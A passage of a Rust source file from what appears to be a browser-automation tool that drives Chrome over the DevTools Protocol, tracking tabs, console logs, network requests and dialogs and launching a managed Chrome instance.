            bail!("BrowserEventHub is disconnected");
        }
        let id = self.next_id.fetch_add(1, Ordering::Relaxed);
        let mut msg = serde_json::json!({
            "id": id,
            "method": method,
            "params": params,
        });
        if let Some(sid) = session_id {
            msg["sessionId"] = serde_json::json!(sid);
        }

        let (tx, rx) = oneshot::channel();
        {
            let mut pending = self
                .pending
                .lock()
                .map_err(|_| anyhow::anyhow!("BrowserEventHub pending lock poisoned"))?;
            pending.insert(id, tx);
        }

        if let Err(e) = self.outgoing_tx.send(msg.to_string()) {
            if let Ok(mut pending) = self.pending.lock() {
                pending.remove(&id);
            }
            bail!("Failed to enqueue BrowserEventHub command {method}: {e}");
        }

        match timeout(dur, rx).await {
            Ok(Ok(res)) => res,
            Ok(Err(_)) => bail!("BrowserEventHub command {method} canceled (connection closed)"),
            Err(_) => {
                if let Ok(mut pending) = self.pending.lock() {
                    pending.remove(&id);
                }
                bail!(
                    "BrowserEventHub command {method} timed out after {}ms",
                    dur.as_millis()
                );
            }
        }
    }

    async fn attach_page_target(
        self: &Arc<Self>,
        target_id: &str,
        url: Option<&str>,
    ) -> Result<()> {
        if let Some(u) = url
            && should_ignore_page_url(u)
        {
            return Ok(());
        }

        {
            let mut st = self
                .state
                .lock()
                .map_err(|_| anyhow::anyhow!("HubState lock poisoned"))?;
            if st.target_to_session.contains_key(target_id)
                || !st.attaching.insert(target_id.to_string())
            {
                return Ok(());
            }
        }

        let attach_res = self
            .send_cmd_timeout(
                None,
                "Target.attachToTarget",
                serde_json::json!({
                    "targetId": target_id,
                    "flatten": true,
                }),
                Duration::from_secs(3),
            )
            .await;

        let session_id = match attach_res {
            Ok(val) => match val.get("sessionId").and_then(|v| v.as_str()) {
                Some(sid) => sid.to_string(),
                None => {
                    if let Ok(mut st) = self.state.lock() {
                        st.attaching.remove(target_id);
                    }
                    bail!("Target.attachToTarget returned no sessionId");
                }
            },
            Err(e) => {
                if let Ok(mut st) = self.state.lock() {
                    st.attaching.remove(target_id);
                }
                return Err(e);
            }
        };

        if let Ok(mut st) = self.state.lock() {
            st.attaching.remove(target_id);
            st.session_to_target
                .insert(session_id.clone(), target_id.to_string());
            st.target_to_session
                .insert(target_id.to_string(), session_id.clone());
        }

        // Best-effort domain enables and visibility hook on the flattened session.
        let short = Duration::from_secs(2);
        let _ = self
            .send_cmd_timeout(
                Some(&session_id),
                "Page.enable",
                serde_json::json!({}),
                short,
            )
            .await;
        let _ = self
            .send_cmd_timeout(
                Some(&session_id),
                "Runtime.enable",
                serde_json::json!({}),
                short,
            )
            .await;
        let _ = self
            .send_cmd_timeout(
                Some(&session_id),
                "Network.enable",
                serde_json::json!({}),
                short,
            )
            .await;
        let _ = self
            .send_cmd_timeout(
                Some(&session_id),
                "Runtime.addBinding",
                serde_json::json!({ "name": "__archonVisibility" }),
                short,
            )
            .await;
        let _ = self
            .send_cmd_timeout(
                Some(&session_id),
                "Page.addScriptToEvaluateOnNewDocument",
                serde_json::json!({ "source": JS_VISIBILITY_HOOK }),
                short,
            )
            .await;

        // Immediately evaluate the hook so we capture current visibility/focus
        // even for tabs that were already open before the hub connected.
        if let Ok(eval_res) = self
            .send_cmd_timeout(
                Some(&session_id),
                "Runtime.evaluate",
                serde_json::json!({
                    "expression": JS_VISIBILITY_HOOK,
                    "returnByValue": true,
                }),
                Duration::from_millis(800),
            )
            .await
            && let Some(val) = eval_res.pointer("/result/value")
        {
            let visible = val.get("state").and_then(|v| v.as_str()) == Some("visible");
            let focused = val
                .get("focused")
                .and_then(|v| v.as_bool())
                .unwrap_or(false);
            let page_url = val.get("url").and_then(|v| v.as_str());
            let page_title = val.get("title").and_then(|v| v.as_str());
            if let Ok(mut st) = self.state.lock() {
                let _ = st.update_target_visibility(
                    target_id, visible, focused, "init", page_url, page_title,
                );
            }
        }

        Ok(())
    }

    async fn ensure_targets_attached(self: &Arc<Self>, pages: &[PageTarget]) {
        let missing: Vec<(String, String)> = {
            let Ok(st) = self.state.lock() else {
                return;
            };
            pages
                .iter()
                .filter(|p| {
                    !should_ignore_page_url(&p.url)
                        && !st.target_to_session.contains_key(&p.id)
                        && !st.attaching.contains(&p.id)
                })
                .map(|p| (p.id.clone(), p.url.clone()))
                .collect()
        };

        if missing.is_empty() {
            return;
        }

        let mut handles = Vec::with_capacity(missing.len());
        for (tid, url) in missing {
            let hub = Arc::clone(self);
            handles.push(tokio::spawn(async move {
                let _ = hub.attach_page_target(&tid, Some(&url)).await;
            }));
        }
        for h in handles {
            let _ = timeout(Duration::from_secs(2), h).await;
        }
    }

    /// Lightweight live visibility probe across attached page sessions when
    /// no tab is currently marked visible (e.g. after closing the active tab).
    async fn probe_visibility(self: &Arc<Self>, pages: &[PageTarget]) {
        let targets_to_probe: Vec<(String, String)> = {
            let Ok(st) = self.state.lock() else {
                return;
            };
            pages
                .iter()
                .filter_map(|p| {
                    if st.pending_dialogs.contains_key(&p.id) {
                        return None;
                    }
                    let sid = st.target_to_session.get(&p.id)?;
                    Some((p.id.clone(), sid.clone()))
                })
                .collect()
        };

        let mut handles = Vec::with_capacity(targets_to_probe.len());
        for (tid, sid) in targets_to_probe {
            let hub = Arc::clone(self);
            handles.push(tokio::spawn(async move {
                let expr = "({ state: document.visibilityState || 'hidden', focused: typeof document.hasFocus === 'function' ? document.hasFocus() : false, url: location.href || '', title: document.title || '' })";
                if let Ok(res) = hub
                    .send_cmd_timeout(
                        Some(&sid),
                        "Runtime.evaluate",
                        serde_json::json!({ "expression": expr, "returnByValue": true }),
                        Duration::from_millis(400),
                    )
                    .await
                    && let Some(val) = res.pointer("/result/value")
                {
                    let visible = val.get("state").and_then(|v| v.as_str()) == Some("visible");
                    let focused = val
                        .get("focused")
                        .and_then(|v| v.as_bool())
                        .unwrap_or(false);
                    let url = val.get("url").and_then(|v| v.as_str());
                    let title = val.get("title").and_then(|v| v.as_str());
                    if let Ok(mut st) = hub.state.lock() {
                        let _ = st.update_target_visibility(
                            &tid, visible, focused, "probe", url, title,
                        );
                    }
                }
            }));
        }
        for h in handles {
            let _ = timeout(Duration::from_millis(500), h).await;
        }
    }

    async fn resolve_active_target<'a>(
        self: &Arc<Self>,
        pages: &'a [PageTarget],
        tab_selector: Option<&str>,
    ) -> Result<&'a PageTarget> {
        if pages.is_empty() {
            bail!("No 'page' target found in CDP target list. Is a tab open?");
        }
        if tab_selector.is_some_and(|s| !s.trim().is_empty()) {
            return resolve_page_target(pages, tab_selector);
        }

        self.ensure_targets_attached(pages).await;

        if pages.len() == 1 {
            return Ok(&pages[0]);
        }

        let picked = self.state.lock().ok().and_then(|st| {
            pick_active_target_id(pages, &st.targets, st.active_target_id.as_deref())
                .map(str::to_owned)
        });
        if let Some(id) = picked
            && let Some(found) = pages.iter().find(|p| p.id == id)
        {
            return Ok(found);
        }

        // No visible tab recorded yet — probe attached sessions directly.
        self.probe_visibility(pages).await;
        let picked = self.state.lock().ok().and_then(|st| {
            pick_active_target_id(pages, &st.targets, st.active_target_id.as_deref())
                .map(str::to_owned)
        });
        if let Some(id) = picked
            && let Some(found) = pages.iter().find(|p| p.id == id)
        {
            return Ok(found);
        }

        Ok(&pages[0])
    }

    fn has_pending_dialog(&self, target_id: &str) -> bool {
        self.state
            .lock()
            .ok()
            .is_some_and(|st| st.pending_dialogs.contains_key(target_id))
    }

    fn pending_dialogs(&self) -> Vec<DialogInfo> {
        self.state
            .lock()
            .ok()
            .map(|st| st.pending_dialogs.values().cloned().collect())
            .unwrap_or_default()
    }

    fn dialog_policy(&self) -> DialogPolicy {
        self.state
            .lock()
            .ok()
            .map(|st| st.dialog_policy)
            .unwrap_or(DialogPolicy::Manual)
    }

    fn set_dialog_policy(&self, policy: DialogPolicy) {
        if let Ok(mut st) = self.state.lock() {
            st.dialog_policy = policy;
        }
    }

    async fn handle_dialog(
        self: &Arc<Self>,
        target_id: Option<&str>,
        accept: bool,
        prompt_text: Option<&str>,
    ) -> Result<String> {
        let (tid, sid, dialog) = {
            let st = self
                .state
                .lock()
                .map_err(|_| anyhow::anyhow!("HubState lock poisoned"))?;
            let chosen = if let Some(id) = target_id {
                st.pending_dialogs.get(id).cloned()
            } else if let Some(ref active) = st.active_target_id {
                st.pending_dialogs
                    .get(active)
                    .cloned()
                    .or_else(|| st.pending_dialogs.values().next().cloned())
            } else {
                st.pending_dialogs.values().next().cloned()
            };
            let Some(info) = chosen else {
                bail!("No open JavaScript dialog found.");
            };
            let Some(sid) = st.target_to_session.get(&info.target_id).cloned() else {
                bail!(
                    "Dialog is open on tab '{}', but the Event Hub has no attached session for it.",
                    info.target_id
                );
            };
            (info.target_id.clone(), sid, info)
        };

        let mut params = serde_json::json!({ "accept": accept });
        if let Some(txt) = prompt_text {
            params["promptText"] = serde_json::json!(txt);
        }
        self.send_cmd_timeout(
            Some(&sid),
            "Page.handleJavaScriptDialog",
            params,
            Duration::from_secs(5),
        )
        .await?;

        if let Ok(mut st) = self.state.lock() {
            st.pending_dialogs.remove(&tid);
        }

        let verb = if accept { "Accepted" } else { "Dismissed" };
        Ok(format!(
            "{verb} {} dialog on tab {tid}: {:?}",
            dialog.dialog_type, dialog.message
        ))
    }

    fn active_blocking_requests(&self, target_id: &str) -> usize {
        let now = Instant::now();
        self.state
            .lock()
            .ok()
            .map(|st| {
                st.in_flight
                    .values()
                    .filter(|r| r.target_id == target_id && is_idle_blocking_request(r, now))
                    .count()
            })
            .unwrap_or(0)
    }

    fn is_target_loading(&self, target_id: &str) -> bool {
        self.state
            .lock()
            .ok()
            .and_then(|st| st.targets.get(target_id).map(|t| t.is_loading))
            .unwrap_or(false)
    }

    fn latest_event_seq(&self) -> u64 {
        self.state
            .lock()
            .ok()
            .map(|st| st.next_seq.saturating_sub(1))
            .unwrap_or(0)
    }

    fn target_badges(&self, target_id: &str) -> TargetBadges {
        let now = Instant::now();
        let Ok(st) = self.state.lock() else {
            return TargetBadges::default();
        };
        let target = st.targets.get(target_id);
        let in_flight_requests = st
            .in_flight
            .values()
            .filter(|r| r.target_id == target_id && is_idle_blocking_request(r, now))
            .count();
        let console_errors = st
            .console
            .iter()
            .filter(|c| {
                c.target_id == target_id && matches!(c.level.as_str(), "error" | "exception")
            })
            .count();
        TargetBadges {
            visible: target.is_some_and(|t| t.visible),
            focused: target.is_some_and(|t| t.focused),
            loading: target.is_some_and(|t| t.is_loading),
            has_dialog: st.pending_dialogs.contains_key(target_id),
            in_flight_requests,
            console_errors,
        }
    }

    fn summary_counts(&self, target_id: Option<&str>) -> HubSummaryCounts {
        let now = Instant::now();
        let Ok(st) = self.state.lock() else {
            return HubSummaryCounts::default();
        };
        let matches_target = |tid: &str| target_id.is_none_or(|wanted| wanted == tid);
        HubSummaryCounts {
            tracked_targets: st.targets.len(),
            total_events: st.events.len(),
            console_errors: st
                .console
                .iter()
                .filter(|c| {
                    matches_target(&c.target_id)
                        && matches!(c.level.as_str(), "error" | "exception")
                })
                .count(),
            in_flight_requests: st
                .in_flight
                .values()
                .filter(|r| matches_target(&r.target_id) && is_idle_blocking_request(r, now))
                .count(),
            failed_requests: st
                .network
                .iter()
                .filter(|n| {
                    matches_target(&n.target_id)
                        && (n.state == "failed" || n.status.is_some_and(|s| s >= 400))
                })
                .count(),
            active_downloads: st
                .downloads
                .values()
                .filter(|d| d.state == "inProgress")
                .count(),
            dialog_policy: st.dialog_policy.as_str(),
        }
    }

    fn query_events(
        &self,
        target_id: Option<&str>,
        category: Option<&str>,
        text: Option<&str>,
        since: Option<u64>,
        limit: usize,
    ) -> (Vec<BrowserEventRecord>, u64) {
        let Ok(st) = self.state.lock() else {
            return (Vec::new(), 0);
        };
        let cat_lower = category
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .map(str::to_ascii_lowercase);
        let text_lower = text
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .map(str::to_ascii_lowercase);

        let mut matched: Vec<BrowserEventRecord> = st
            .events
            .iter()
            .filter(|e| since.is_none_or(|s| e.seq > s))
            .filter(|e| target_id.is_none_or(|tid| e.target_id.as_deref() == Some(tid)))
            .filter(|e| {
                cat_lower.as_ref().is_none_or(|c| {
                    e.category.to_ascii_lowercase() == *c
                        || e.event.to_ascii_lowercase().contains(c)
                })
            })
            .filter(|e| {
                text_lower.as_ref().is_none_or(|q| {
                    e.summary.to_ascii_lowercase().contains(q)
                        || e.event.to_ascii_lowercase().contains(q)
                        || e.details
                            .as_ref()
                            .is_some_and(|d| d.to_string().to_ascii_lowercase().contains(q))
                })
            })
            .cloned()
            .collect();

        if matched.len() > limit {
            matched = matched.split_off(matched.len() - limit);
        }
        let latest_seq = st.next_seq.saturating_sub(1);
        (matched, latest_seq)
    }

    fn query_console(
        &self,
        target_id: Option<&str>,
        level: Option<&str>,
        text: Option<&str>,
        limit: usize,
    ) -> Vec<ConsoleEntry> {
        let Ok(st) = self.state.lock() else {
            return Vec::new();
        };
        let level_lower = level
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .map(str::to_ascii_lowercase);
        let text_lower = text
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .map(str::to_ascii_lowercase);

        let mut matched: Vec<ConsoleEntry> = st
            .console
            .iter()
            .filter(|c| target_id.is_none_or(|tid| c.target_id == tid))
            .filter(|c| {
                level_lower.as_ref().is_none_or(|lvl| match lvl.as_str() {
                    "errors" => matches!(c.level.as_str(), "error" | "exception"),
                    "warn" => c.level == "warning",
                    other => c.level.to_ascii_lowercase() == other,
                })
            })
            .filter(|c| {
                text_lower.as_ref().is_none_or(|q| {
                    c.message.to_ascii_lowercase().contains(q)
                        || c.url
                            .as_deref()
                            .is_some_and(|u| u.to_ascii_lowercase().contains(q))
                })
            })
            .cloned()
            .collect();

        if matched.len() > limit {
            matched = matched.split_off(matched.len() - limit);
        }
        matched
    }

    fn query_network(
        &self,
        target_id: Option<&str>,
        filter: Option<&str>,
        text: Option<&str>,
        limit: usize,
    ) -> (Vec<NetworkEntry>, usize) {
        let Ok(st) = self.state.lock() else {
            return (Vec::new(), 0);
        };
        let now = Instant::now();
        let filter_lower = filter
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .map(str::to_ascii_lowercase);
        let text_lower = text
            .map(str::trim)
            .filter(|s| !s.is_empty())
            .map(str::to_ascii_lowercase);

        let in_flight_entries: Vec<NetworkEntry> = st
            .in_flight
            .values()
            .filter(|r| target_id.is_none_or(|tid| r.target_id == tid))
            .map(|r| NetworkEntry {
                seq: 0,
                timestamp_ms: r.started_at_ms,
                target_id: r.target_id.clone(),
                method: r.method.clone(),
                url: r.url.clone(),
                resource_type: r.resource_type.clone(),
                state: "in_flight".into(),
                status: r.status,
                mime_type: r.mime_type.clone(),
                duration_ms: Some(now.saturating_duration_since(r.started_at).as_millis() as u64),
                encoded_bytes: None,
                error_text: None,
            })
            .collect();
        let in_flight_count = in_flight_entries.len();

        let mut combined: Vec<NetworkEntry> = st
            .network
            .iter()
            .filter(|n| target_id.is_none_or(|tid| n.target_id == tid))
            .cloned()
            .collect();
        combined.extend(in_flight_entries);

        let mut matched: Vec<NetworkEntry> = combined
            .into_iter()
            .filter(|n| {
                filter_lower.as_ref().is_none_or(|f| match f.as_str() {
                    "failed" | "error" | "errors" => {
                        n.state == "failed" || n.status.is_some_and(|s| s >= 400)
                    }
                    "in_flight" | "pending" | "active" => n.state == "in_flight",
                    "completed" | "ok" => {
                        n.state == "completed" && n.status.is_none_or(|s| s < 400)
                    }
                    other => n.resource_type.to_ascii_lowercase() == other,
                })
            })
            .filter(|n| {
                text_lower.as_ref().is_none_or(|q| {
                    n.url.to_ascii_lowercase().contains(q)
                        || n.method.to_ascii_lowercase().contains(q)
                        || n.mime_type
                            .as_deref()
                            .is_some_and(|m| m.to_ascii_lowercase().contains(q))
                        || n.error_text
                            .as_deref()
                            .is_some_and(|e| e.to_ascii_lowercase().contains(q))
                })
            })
            .collect();

        if matched.len() > limit {
            matched = matched.split_off(matched.len() - limit);
        }
        (matched, in_flight_count)
    }

    fn reset_events(&self) {
        if let Ok(mut st) = self.state.lock() {
            st.events.clear();
        }
    }

    fn reset_console(&self) {
        if let Ok(mut st) = self.state.lock() {
            st.console.clear();
        }
    }

    fn reset_network(&self) {
        if let Ok(mut st) = self.state.lock() {
            st.network.clear();
        }
    }

    /// Event-driven wait until `target_id` finishes loading and has zero
    /// blocking in-flight network requests for `idle_window`, up to `max_wait`.
    async fn wait_for_idle(
        &self,
        target_id: &str,
        idle_window: Duration,
        max_wait: Duration,
    ) -> IdleWaitReport {
        let start = Instant::now();
        let deadline = start + max_wait;
        let baseline_seq = self.latest_event_seq();
        let mut rx = self.broadcast_tx.subscribe();
        let mut quiet_since: Option<Instant> = None;

        let settled = loop {
            let now = Instant::now();
            let busy =
                self.is_target_loading(target_id) || self.active_blocking_requests(target_id) > 0;
            if busy {
                quiet_since = None;
            } else {
                let since = *quiet_since.get_or_insert(now);
                if now.saturating_duration_since(since) >= idle_window {
                    break true;
                }
            }

            if now >= deadline {
                break false;
            }

            let next_wake = match quiet_since {
                Some(since) => (since + idle_window).min(deadline),
                None => (now + Duration::from_millis(200)).min(deadline),
            };
            let wait_dur = next_wake.saturating_duration_since(Instant::now());

            tokio::select! {
                ev = rx.recv() => {
                    match ev {
                        Ok(rec) if rec.target_id.as_deref() == Some(target_id) => {
                            if matches!(
                                rec.event.as_str(),
                                "frame_started_loading" | "frame_navigated"
                            ) {
                                quiet_since = None;
                            }
                        }
                        Ok(_) => {}
                        Err(broadcast::error::RecvError::Lagged(_)) => {}
                        Err(broadcast::error::RecvError::Closed) => break false,
                    }
                }
                _ = sleep(wait_dur) => {}
            }
        };

        let (console_errors, failed_requests) = self
            .state
            .lock()
            .ok()
            .map(|st| {
                let errs = st
                    .console
                    .iter()
                    .filter(|c| {
                        c.seq > baseline_seq
                            && c.target_id == target_id
                            && matches!(c.level.as_str(), "error" | "exception")
                    })
                    .count();
                let fails = st
                    .network
                    .iter()
                    .filter(|n| {
                        n.seq > baseline_seq
                            && n.target_id == target_id
                            && (n.state == "failed" || n.status.is_some_and(|s| s >= 400))
                    })
                    .count();
                (errs, fails)
            })
            .unwrap_or((0, 0));

        IdleWaitReport {
            target_id: target_id.to_string(),
            settled,
            elapsed_ms: start.elapsed().as_millis() as u64,
            idle_window_ms: idle_window.as_millis() as u64,
            remaining_in_flight: self.active_blocking_requests(target_id),
            console_errors_during_wait: console_errors,
            failed_requests_during_wait: failed_requests,
        }
    }

    fn close(&self) {
        self.connected.store(false, Ordering::SeqCst);
        if let Ok(mut tasks) = self.tasks.lock() {
            for handle in tasks.drain(..) {
                handle.abort();
            }
        }
        if let Ok(mut pending) = self.pending.lock() {
            for (_, tx) in pending.drain() {
                let _ = tx.send(Err(anyhow::anyhow!("BrowserEventHub closed")));
            }
        }
    }
}

pub struct BrowserRegistry {
    session: Mutex<Option<Arc<CdpSession>>>,
    hub: Mutex<Option<Arc<BrowserEventHub>>>,
}

impl BrowserRegistry {
    pub fn global() -> Arc<Self> {
        static INSTANCE: OnceLock<Arc<BrowserRegistry>> = OnceLock::new();
        INSTANCE
            .get_or_init(|| {
                Arc::new(Self {
                    session: Mutex::new(None),
                    hub: Mutex::new(None),
                })
            })
            .clone()
    }

    /// Ensure the persistent `BrowserEventHub` is connected to Chrome on `port`.
    async fn ensure_hub(&self, port: u16) -> Result<Arc<BrowserEventHub>> {
        let mut guard = self.hub.lock().await;
        if let Some(ref existing) = *guard {
            if existing.port == port && existing.is_connected() {
                return Ok(Arc::clone(existing));
            }
            existing.close();
            *guard = None;
        }
        let hub = BrowserEventHub::connect(port).await?;
        *guard = Some(Arc::clone(&hub));
        Ok(hub)
    }

    async fn current_hub(&self, port: u16) -> Option<Arc<BrowserEventHub>> {
        let guard = self.hub.lock().await;
        guard
            .as_ref()
            .filter(|h| h.port == port && h.is_connected())
            .cloned()
    }

    /// `true` if a CDP endpoint is already serving on `port`.
    async fn cdp_reachable(port: u16) -> bool {
        reqwest::get(format!("http://127.0.0.1:{port}/json"))
            .await
            .is_ok_and(|r| r.status().is_success())
    }

    /// Wait for a freshly spawned Chrome to expose its CDP endpoint on `port`.
    /// Bails early if the Chrome job exited before it was ready.
    async fn wait_for_cdp_ready(port: u16, job_id: &str) -> Result<()> {
        let client = reqwest::Client::builder()
            .timeout(Duration::from_millis(500))
            .build()?;
        let url = format!("http://127.0.0.1:{port}/json");
        let deadline = Instant::now() + Duration::from_secs(CDP_START_TIMEOUT_SECS);
        let reg = ProcessRegistry::global();

        while Instant::now() < deadline {
            let job_finished = reg
                .list()
                .await
                .into_iter()
                .find(|j| j.id == job_id)
                .is_some_and(|j| j.finished);
            if job_finished {
                let out = reg.output(job_id, 20).await.unwrap_or_default();
                bail!(
                    "Managed Chrome exited before its CDP endpoint was ready (job {job_id}).\n{out}"
                );
            }
            if let Ok(resp) = client.get(&url).send().await
                && resp.status().is_success()
            {
                return Ok(());
            }
            sleep(Duration::from_millis(100)).await;
        }

        let out = reg.output(job_id, 20).await.unwrap_or_default();
        bail!("Timed out waiting for managed Chrome to serve CDP at {url}\n{out}");
    }

    /// Connect to Chrome over CDP on `port`.
    ///
    /// Attaches if a Chrome with remote debugging is already listening;
    /// otherwise spawns a visible Chrome instance as a background job (via
    /// [`ProcessRegistry::start_with`]) and attaches once it is ready.
    async fn connect_cdp(port: u16, profile_dir: &str) -> Result<Arc<CdpSession>> {
        // Fast path: attach to an already-running Chrome.
        if Self::cdp_reachable(port).await {
            return Ok(Arc::new(CdpSession::connect(port).await?));
        }

        let chrome_bin = find_chrome_binary().with_context(|| {
            format!(
                "Nothing is listening on CDP port {port} and no Chrome/Chromium binary was found. \n\
                 Install one (e.g. google-chrome-stable), set CHROME_BIN, or start Chrome manually \n\
                 with --remote-debugging-port={port}"
            )
        })?;

        let profile = expand_tilde(profile_dir);
        std::fs::create_dir_all(&profile).with_context(|| {
            format!(
                "Failed to create CDP profile directory {}",
                profile.display()
            )
        })?;

        let args: Vec<String> = vec![
            format!("--remote-debugging-port={port}"),
            format!("--user-data-dir={}", profile.display()),
            "--remote-allow-origins=*".into(),
            "--no-first-run".into(),
            "--no-default-browser-check".into(),
            format!("--window-size={}", random_window_size()),
            format!("--user-agent={REALISTIC_UA}"),
            "about:blank".into(),
        ];

        let reg = ProcessRegistry::global();
        let job = reg
            .start_with(&SpawnOptions {
                command: chrome_bin.to_string_lossy().into_owned(),
                args: args.clone(),
                cwd: None,
                env: vec![],
                source: "browser".into(),
            })
            .await?;
        info!(
            "Spawning managed Chrome for CDP (job {}): {} {}",
            job.id,
            chrome_bin.display(),
            args.join(" ")
        );

        let connected = async {
            Self::wait_for_cdp_ready(port, &job.id).await?;
            CdpSession::connect(port).await
        }
        .await;

        match connected {
            Ok(session) => {
                session.set_managed_job(Some(job.id));
                Ok(Arc::new(session))
            }
            Err(e) => {
                // Don't leave a half-started Chrome running.
                let _ = reg.kill(&job.id).await;
                Err(e)
            }
        }
    }

    async fn get_or_init(
        &self,
        port: u16,
        cdp_profile_dir: &str,
        tab_selector: Option<&str>,
    ) -> Result<Arc<CdpSession>> {
        let tab_sel = tab_selector.map(str::trim).filter(|s| !s.is_empty());
        let mut guard = self.session.lock().await;

        if let Some(ref existing) = *guard {
            let hub = self.ensure_hub(port).await.ok();
            let dialog_blocking = hub
                .as_ref()
                .is_some_and(|h| h.has_pending_dialog(&existing.target_id));
            let alive = dialog_blocking || existing.is_alive().await;
            if alive {
                match list_page_targets(port).await {
                    Ok(pages) if !pages.is_empty() => {
                        let desired = match hub.as_ref() {
                            Some(h) => h.resolve_active_target(&pages, tab_sel).await?,
                            None => resolve_page_target(&pages, tab_sel)?,
                        };
                        if desired.id == existing.target_id {
                            return Ok(Arc::clone(existing));
                        }
                        info!(
                            "Switching CDP session from tab '{}' to '{}'",
                            existing.target_id, desired.id
                        );
                        let next = CdpSession::connect_target(desired).await?;
                        next.set_managed_job(existing.take_managed_job());
                        let next = Arc::new(next);
                        *guard = Some(Arc::clone(&next));
                        return Ok(next);
                    }
                    Ok(_) if tab_sel.is_some() => {
                        bail!("No 'page' target found in CDP target list. Is a tab open?");
                    }
                    Err(e) if tab_sel.is_some() => {
                        return Err(e);
                    }
                    Ok(_) | Err(_) => {
                        return Ok(Arc::clone(existing));
                    }
                }
            }
            warn!("Existing browser session is stale; reconnecting...");
            if let Some(stale) = guard.take() {
                let _ = stale.close().await;
            }
        }

        let session = Self::connect_cdp(port, cdp_profile_dir).await?;
        // Store immediately so a managed Chrome process is never leaked if tab switching fails.
        *guard = Some(Arc::clone(&session));

        // Start the persistent browser-level Event Hub now that Chrome is guaranteed up.
        let hub = self.ensure_hub(port).await.ok();

        if let Ok(pages) = list_page_targets(port).await
            && !pages.is_empty()
        {
            let desired = match hub.as_ref() {
                Some(h) => h.resolve_active_target(&pages, tab_sel).await?,
                None => resolve_page_target(&pages, tab_sel)?,
            };
            if desired.id != session.target_id {
                let next = CdpSession::connect_target(desired).await?;
                next.set_managed_job(session.take_managed_job());
                let next = Arc::new(next);
                *guard = Some(Arc::clone(&next));
                return Ok(next);
            }
        } else if let Some(sel) = tab_sel {
            let pages = list_page_targets(port).await?;
            let desired = resolve_page_target(&pages, Some(sel))?;
            if desired.id != session.target_id {
                let next = CdpSession::connect_target(desired).await?;
                next.set_managed_job(session.take_managed_job());
                let next = Arc::new(next);
                *guard = Some(Arc::clone(&next));
                return Ok(next);
            }
        }

        Ok(session)
    }

    pub async fn status(&self, port: u16, tab_selector: Option<&str>) -> String {
        let reachable = Self::cdp_reachable(port).await;
        if !reachable {
            let has_session = self.session.lock().await.is_some();
            if !has_session {
                return "Browser status: inactive (no open session).".into();
            }
            return "Browser status: disconnected (CDP endpoint unreachable).".into();
        }

        let hub = self.ensure_hub(port).await.ok();
        let pages = list_page_targets(port).await.unwrap_or_default();

        // Re-resolve the live active tab (or explicit tab_id) instead of returning stale state.
        let resolved_page = if !pages.is_empty() {
            match hub.as_ref() {
                Some(h) => h
                    .resolve_active_target(&pages, tab_selector)
                    .await
                    .ok()
                    .cloned(),
                None => resolve_page_target(&pages, tab_selector).ok().cloned(),
            }
        } else {
            None
        };

        let (label, url, title, target_id) = {
            let mut guard = self.session.lock().await;
            if let Some(ref desired) = resolved_page {
                let need_switch = match guard.as_ref() {
                    Some(existing) => {
                        // A pending JS dialog blocks CDP commands on that session,
                        // so we skip the liveness probe to avoid a 2 s timeout.
                        // Assumption: stale dialog entries are cleaned up by
                        // `Target.targetDestroyed`; the only gap is an abrupt
                        // WebSocket drop without a destroy event (rare).
                        let dialog_open = hub
                            .as_ref()
                            .is_some_and(|h| h.has_pending_dialog(&existing.target_id));
                        existing.target_id != desired.id
                            || (!dialog_open && !existing.is_alive().await)
                    }
                    None => true,
                };
                if need_switch && let Ok(next) = CdpSession::connect_target(desired).await {
                    if let Some(ref prev) = *guard {
                        next.set_managed_job(prev.take_managed_job());
                    }
                    *guard = Some(Arc::new(next));
                }
            }

            if let Some(ref session) = *guard {
                let dialog_open = hub
                    .as_ref()
                    .is_some_and(|h| h.has_pending_dialog(&session.target_id));
                let (u, t) = if dialog_open {
                    let fallback = resolved_page.as_ref();
                    (
                        fallback.map(|p| p.url.clone()).unwrap_or_default(),
                        fallback.map(|p| p.title.clone()).unwrap_or_default(),
                    )
                } else {
                    (
                        session.current_url().await.unwrap_or_else(|_| {
                            resolved_page
                                .as_ref()
                                .map(|p| p.url.clone())
                                .unwrap_or_default()
                        }),
                        session.title().await.unwrap_or_else(|_| {
                            resolved_page
                                .as_ref()
                                .map(|p| p.title.clone())
                                .unwrap_or_default()
                        }),
                    )
                };
                (session.label(), u, t, session.target_id.clone())
            } else if let Some(ref page) = resolved_page {
                (
                    "CDP (attached)".into(),
                    page.url.clone(),
                    page.title.clone(),
                    page.id.clone(),
                )
            } else {
                return "Browser status: active (no open page tabs).".into();
            }
        };

        let mut out = format!(
            "Browser status: active ({label})\nActive Tab: {target_id}\nURL: {url}\nTitle: {title}\nOpen Tabs: {}",
            pages.len()
        );

        if let Some(ref h) = hub {
            let counts = h.summary_counts(Some(&target_id));
            let _ = write!(
                out,
                "\nEvent Hub: connected ({} tracked tab(s), {} buffered event(s))\nTab Telemetry: {} console error(s), {} in-flight request(s), {} failed/4xx+ request(s)\nDialog Policy: {}",
                counts.tracked_targets,
                counts.total_events,
                counts.console_errors,
                counts.in_flight_requests,
                counts.failed_requests,
                counts.dialog_policy,
            );
            if counts.active_downloads > 0 {
                let _ = write!(out, "\nActive Downloads: {}", counts.active_downloads);
            }
            let dialogs = h.pending_dialogs();
            if !dialogs.is_empty() {
                for d in dialogs {
                    let _ = write!(
                        out,
                        "\nPending Dialog [{}]: {} {:?}",
                        d.target_id, d.dialog_type, d.message
                    );
                }
            }
        } else {
            out.push_str("\nEvent Hub: unavailable");
        }

        out
    }

    pub async fn close(&self) -> Result<String> {
        if let Some(hub) = self.hub.lock().await.take() {
            hub.close();
        }
        let existing = self.session.lock().await.take();
        match existing {
            Some(session) => {
                let _ = session.close().await;
                Ok("Browser session closed.".into())
            }
            None => Ok("No active browser session.".into()),
        }
    }

    /// Called by `CoreEngine::run` on shutdown.
    pub async fn shutdown(&self) {
        if let Some(hub) = self.hub.lock().await.take() {
            hub.close();
        }
        if let Some(session) = self.session.lock().await.take() {
            info!("Shutting down active browser session...");
            let _ = session.close().await;
        }
    }
}

/// Returns `true` if the script contains a *top-level* `return` statement.
///
/// A `return` only counts as top-level when it is **not** nested inside a
/// function body (a `function (...) { ... }`, `function { ... }`, or
/// `=> { ... }` body). This correctly ignores `return`s that belong to an
/// inner callback (for example
/// `[1,2,3].map(function (x) { return x * 2; })`), which would otherwise
/// suppress the required top-level `return` and make the whole expression
/// evaluate to `undefined` (serialised as `null`).
///
